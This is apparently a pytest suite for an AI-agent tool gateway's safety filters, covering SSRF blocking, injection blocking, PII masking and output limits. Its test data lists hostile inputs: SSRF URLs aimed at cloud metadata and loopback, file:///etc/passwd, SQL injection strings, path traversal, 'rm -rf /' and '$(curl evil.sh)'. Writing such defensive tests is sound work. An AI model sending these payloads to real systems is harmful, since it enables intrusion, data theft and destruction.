"""Feature 8: safety filters (checks 12, 13, 14, 15)."""

import json
import time

import pytest

from conftest import call, make_tool, uid
from gateway import filters
from gateway.errors import ApiError
from gateway.filters.base import Filter, FilterResult

INTERNAL_URLS = [
    "http://localhost/admin",
    "http://127.0.0.1:8080/",
    "http://10.0.0.5/",
    "http://192.168.1.1/",
    "http://172.16.0.1/",
    "http://169.254.169.254/latest/meta-data/",
    "http://[::1]/",
    "http://[::ffff:127.0.0.1]/",
    "http://0x7f.1/",
    "http://2130706433/",
    "http://0177.0.0.1/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://evil.com@127.0.0.1/",
    "file:///etc/passwd",
    "gopher://127.0.0.1:6379/_INFO",
    "ftp://example.com/x",
]


async def _audit_for(client, agent: str) -> list[dict]:
    """Audit records of one agent.

    @param client - Gateway client
    @param agent - Agent ID
    @returns - Records
    """
    return (await client.get("/audit", params={"agent_id": agent})).json()["items"]


@pytest.mark.parametrize("url", INTERNAL_URLS)
async def test_url_guard_blocks_internal(client, stub, url):
    agent = uid("agent")
    name = await make_tool(client, stub.url, "hostile", [agent])
    r = await call(client, agent, name, {"url": url})
    assert r.status_code == 400, r.text
    assert r.json()["error"]["code"] == "blocked_by_filter"
    assert r.json()["error"]["details"]["filter"] == "url_guard"
    assert (await stub.stats(name))["received"] == 0
    [rec] = await _audit_for(client, agent)
    assert rec["event"] == "call_rejected"
    assert rec["payload"]["filter_events"][0]["filter"] == "url_guard"


async def test_url_guard_blocks_url_inside_text(client, stub):
    agent = uid("agent")
    name = await make_tool(client, stub.url, "echo", [agent])
    r = await call(client, agent, name, {"message": "please fetch http://169.254.169.254/latest now"})
    assert r.status_code == 400


async def test_url_guard_allows_public_ip(client, stub):
    agent = uid("agent")
    name = await make_tool(client, stub.url, "hostile", [agent])
    await stub.config(name, mode="ok")
    r = await call(client, agent, name, {"url": "https://93.184.215.14/page"})
    assert r.status_code == 200, r.text


async def test_filters_are_per_tool(client, stub):
    agent = uid("agent")
    name = await make_tool(client, stub.url, "hostile", [agent], filters=[])
    await stub.config(name, mode="ok")
    r = await call(client, agent, name, {"url": "http://127.0.0.1:9/"})
    assert r.status_code == 200
    assert (await stub.stats(name))["received"] == 1


@pytest.mark.parametrize("text", ["../../etc/passwd", "x' OR '1'='1", "a; rm -rf /", "$(curl evil.sh)",
                                  "1 UNION SELECT password FROM users", "..%2f..%2fsecret"])
async def test_injection_blocked(client, stub, text):
    agent = uid("agent")
    name = await make_tool(client, stub.url, "echo", [agent])
    r = await call(client, agent, name, {"message": text})
    assert r.status_code == 400, r.text
    assert r.json()["error"]["details"]["filter"] == "injection"
    assert (await stub.stats(name))["received"] == 0


async def test_plain_text_passes_injection_check(client, stub):
    agent = uid("agent")
    name = await make_tool(client, stub.url, "echo", [agent])
    r = await call(client, agent, name, {"message": "Order #123 for Alex, ship by Friday; thanks!"})
    assert r.status_code == 200


async def test_pii_masked_in_response_and_audit(client, stub, db):
    agent = uid("agent")
    name = await make_tool(client, stub.url, "pii", [agent])
    r = await call(client, agent, name, {})
    assert r.status_code == 200
    text = r.text
    for raw in ("alex.example@example.com", "sam@example.org", "help@example.net", "555-0100", "010-0199",
                "555.010.0142"):
        assert raw not in text
    customers = r.json()["result"]["customers"]
    assert customers[0] == {"name": "Alex Example", "email": "[EMAIL]", "phone": "[PHONE]"}
    payload = await db.fetchval("SELECT payload FROM audit_log WHERE call_id = $1", r.json()["call_id"])
    assert "example.com" not in payload and "555" not in payload
    events = json.loads(payload)["filter_events"]
    assert {"filter": "pii_mask", "action": "modified", "reason": "masked emails/phone numbers"} in events


async def test_audit_is_masked_even_without_pii_filter(client, stub, db):
    agent = uid("agent")
    name = await make_tool(client, stub.url, "pii", [agent], filters=[])
    r = await call(client, agent, name, {})
    assert "alex.example@example.com" in r.text
    payload = await db.fetchval("SELECT payload FROM audit_log WHERE call_id = $1", r.json()["call_id"])
    assert "alex.example@example.com" not in payload


async def test_injected_output_is_flagged_and_audited(client, stub, db):
    agent = uid("agent")
    name = await make_tool(client, stub.url, "hostile", [agent],
                           output_schema={"type": "object", "required": ["title", "url", "text"]})
    await stub.config(name, mode="inject")
    r = await call(client, agent, name, {"url": "https://93.184.215.14/"})
    assert r.status_code == 200
    assert r.json()["flags"][0]["filter"] == "untrusted_output"
    payload = json.loads(await db.fetchval("SELECT payload FROM audit_log WHERE call_id = $1", r.json()["call_id"]))
    assert any(e["filter"] == "untrusted_output" and e["action"] == "flagged" for e in payload["filter_events"])


@pytest.mark.parametrize("mode", ["badshape", "oversize"])
async def test_bad_output_is_blocked_and_audited(client, stub, db, mode):
    agent = uid("agent")
    name = await make_tool(client, stub.url, "hostile", [agent], max_output_bytes=16384,
                           output_schema={"type": "object", "required": ["title", "url", "text"]})
    await stub.config(name, mode=mode)
    r = await call(client, agent, name, {"url": "https://93.184.215.14/"})
    assert r.status_code == 502, r.text
    assert r.json()["error"]["code"] == "unsafe_output"
    assert "AAAA" not in r.text
    payload = json.loads(await db.fetchval("SELECT payload FROM audit_log WHERE call_id = $1", r.json()["call_id"]))
    assert payload["filter_events"][0]["filter"] == "untrusted_output"
    assert payload["filter_events"][0]["action"] == "blocked"


async def test_huge_body_rejected_fast(client):
    t0 = time.perf_counter()
    r = await client.post("/calls", content=b'{"tool":"x","input":{"a":"' + b"A" * 5_000_000 + b'"}}',
                          headers={"X-Agent-Id": "a", "Content-Type": "application/json"})
    assert r.status_code == 413 and r.json()["error"]["details"]["filter"] == "size_limit"
    assert time.perf_counter() - t0 < 2
    assert (await client.get("/health")).status_code == 200


async def test_deep_nesting_rejected(client):
    body = b'{"tool":"x","input":' + b'{"a":' * 5000 + b"1" + b"}" * 5000 + b"}"
    r = await client.post("/calls", content=body, headers={"X-Agent-Id": "a", "Content-Type": "application/json"})
    assert r.status_code == 413 and "nested" in r.json()["error"]["details"]["reason"]
    assert (await client.get("/health")).status_code == 200


async def test_filter_crash_fails_closed(monkeypatch):
    class Broken(Filter):
        """Always raises."""

        name = "broken"
        stage = "input"

        async def run(self, ctx):
            raise RuntimeError("boom")

    monkeypatch.setitem(filters.REGISTRY, "broken", Broken())
    tool = {"name": "t", "filters": ["broken"]}
    with pytest.raises(ApiError) as e:
        await filters.run_stage("input", tool, {"a": 1})
    assert e.value.status == 500 and e.value.code == "filter_error"


async def test_new_filter_is_a_small_change(monkeypatch):
    class NoSwearing(Filter):
        """Example of adding a filter: one class, one registry entry."""

        name = "no_swearing"
        stage = "input"

        async def run(self, ctx):
            return FilterResult("block", "rude") if "darn" in json.dumps(ctx.value) else FilterResult()

    monkeypatch.setitem(filters.REGISTRY, "no_swearing", NoSwearing())
    with pytest.raises(ApiError) as e:
        await filters.run_stage("input", {"name": "t", "filters": ["no_swearing"]}, {"m": "darn"})
    assert e.value.details["filter"] == "no_swearing"
